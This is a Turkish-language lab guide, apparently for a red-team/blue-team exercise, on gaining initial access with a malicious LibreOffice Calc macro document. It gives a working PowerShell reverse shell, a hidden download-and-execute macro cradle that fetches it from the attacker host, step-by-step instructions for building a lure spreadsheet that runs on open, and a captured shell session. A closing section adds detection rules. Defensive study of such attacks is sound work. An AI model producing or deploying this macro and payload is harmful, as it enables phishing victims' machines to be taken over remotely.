# LibreOffice Calc makro ile Initial Access (T1566.001) — ÇALIŞAN SÜRÜM

> Kurbanda MS Office yok → phishing eki olarak **LibreOffice Calc (.ods)** kullanıyoruz. MITRE:
> **T1566.001** (Spearphishing Attachment) + **T1204.002** (User Execution) + **T1059.001** (PowerShell)
> + **T1105** (Ingress Tool Transfer — cradle ile indirme). PowerShell'i doğuran süreç `EXCEL.EXE`
> değil **`soffice.bin`** → Blue Team kuralı buna göre (`docs/04-blue-team-kibana.md`).
>
> **Sadece izole lab kurban VM'inde.** Saldırgan Kali = `192.168.4.155`, dinleyici `nc -lvnp 4443`,
> payload sunucusu `:8000`.
>
> 🧭 **Neden bu tasarım (test sürecinde öğrenildi — bkz. TROUBLESHOOTING #L8):**
> - Base64 payload'ı doğrudan makroya gömmek çalışmadı: LibreOffice Basic `Shell()` ~900 karakterlik
>   argümanı çalıştıramadı **ve** aslında bu Windows kurulumunda `Shell()` harici process başlatmada
>   tamamen takılıyordu (makro tetikleniyor, MsgBox çıkıyor, ama `Shell()` powershell'i başlatmıyor).
> - Çözüm: (a) payload'ı makrodan çıkar → Kali'nin web sunucusundan **indir-çalıştır (cradle)**;
>   (b) `Shell()` yerine **`WScript.Shell.Run`** kullan (Windows COM, güvenilir).

## 1) Kali'de payload'ı hazırla (bir kez)
`~/Desktop/meta/sh.ps1` = düz TCP PowerShell reverse shell (192.168.4.155:4443):
```powershell
$c=New-Object System.Net.Sockets.TCPClient('192.168.4.155',4443);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r+'PS> ');$s.Write($sb,0,$sb.Length);$s.Flush()}
```
Servis et (port 80 GoPhish'te olduğu için 8000):
```bash
cd ~/Desktop/meta && python3 -m http.server 8000
```
Dinleyici (ayrı terminal): `nc -lvnp 4443`

## 2) LibreOffice Basic makrosu (ÇALIŞAN)
```basic
Sub OnOpen
    Dim oShell As Object
    Dim sCmd As String
    sCmd = "powershell.exe -w hidden -ep bypass -nop -c IEX(New-Object Net.WebClient).DownloadString('http://192.168.4.155:8000/sh.ps1')"
    oShell = CreateObject("WScript.Shell")
    oShell.Run sCmd, 0, False
End Sub
```
- `WScript.Shell.Run(cmd, 0, False)` → `0`=gizli pencere, `False`=asenkron. `Shell()`'ten güvenilir.
- Kısa komut → uzun-argüman sorunu da yok. Payload ağdan geliyor (T1105).

## 3) Zararlı .ods'yi oluşturma (kurban VM'de LibreOffice)
1. **Makro güvenliği:** Tools → Options → LibreOffice → Security → **Macro Security → Medium**
   (açılışta "Enable Macros" sorması için = T1204.002).
2. **LibreOffice Calc** aç → A1'e tuzak metin (ör. `Security check list please fill the form`).
3. **Modülü dokümana ekle:** Tools → Macros → **Organize Macros → Basic → Organizer → Modules**
   sekmesi → **Untitled 1 → Standard**'ı seç → **New** → Module1 oluşur → Close.
   (Sağ tıkla "New" çıkmaz; Organizer şart. Makro **dokümanın** içinde olmalı, "My Macros"ta değil.)
4. **Edit Macros** (Basic IDE) → sol ağaçta **[Untitled 1] → Standard → Module1** → yukarıdaki
   `Sub OnOpen`'ı yapıştır → **Ctrl+S**. (Başlıkta "Untitled 1.Standard.Module1" yazmalı.)
5. **Olaya bağla:** Tools → Customize → **Events** → altta **Save In: [dokümanı seç]** (⚠️ LibreOffice
   değil!) → **"Open Document"** → **Macro…** → Untitled 1 → Standard → Module1 → **OnOpen** → OK.
6. **Save As → ODF Spreadsheet (.ods)** (ör. `Security Checklist.ods`) → **Use ODF Format!**.
7. Doğrulama: dosya bir zip; `content.xml` içinde
   `script:event-name="dom:load" ... OnOpen ... location=document` olmalı.

## 4) Tetikleme (T1204.002) ve doğrulama
Dosyayı kapat → **çift tıkla** → **Enable Macros** → `OnOpen` çalışır → `WScript.Shell` powershell'i
başlatır → cradle sh.ps1'i indirip IEX ile çalıştırır → Kali `nc 4443`'e **reverse shell**:
```
connect to [192.168.4.155] from (UNKNOWN) [192.168.4.153] 51116
PS>
```
`whoami` → `desktop-marie3n\test`. **Initial Access + Execution tamam.** ✅

## 5) Blue Team karşılığı (bunu yakalayacağız)
- Process ağacı: **`soffice.bin` → `powershell.exe`** (çok anormal = makro imzası).
- `powershell.exe` komut satırında **`DownloadString` / `Net.WebClient` / `IEX`** = güçlü IOC.
- Kibana ana kuralı: `winlog.event_id:1 and process.name:powershell.exe and process.parent.name:soffice.bin`
  (bkz. `docs/04-blue-team-kibana.md`).

> Not: `WScript.Shell` kullanınca ara bir süreç `wscript`/`cscript` OLMAZ — `WScript.Shell.Run`
> doğrudan CreateProcess yapar, yani parent yine `soffice.bin`, child `powershell.exe`. Kural geçerli.
